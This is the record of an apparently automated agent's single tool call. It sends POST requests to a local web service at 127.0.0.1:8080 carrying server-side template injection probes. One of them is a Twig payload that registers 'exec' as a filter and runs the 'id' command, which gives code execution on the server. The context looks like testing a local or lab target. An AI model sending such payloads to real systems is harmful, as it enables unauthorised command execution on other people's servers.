# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"name":"{{params(p)}}"},"fuzztag":true,"max-requests":4,"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/","variables":{"p":["{{7*7}}","{{7*'7'}}","{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}","${7*7}"]}},"identifier":"ssti_twig_probe"}
```

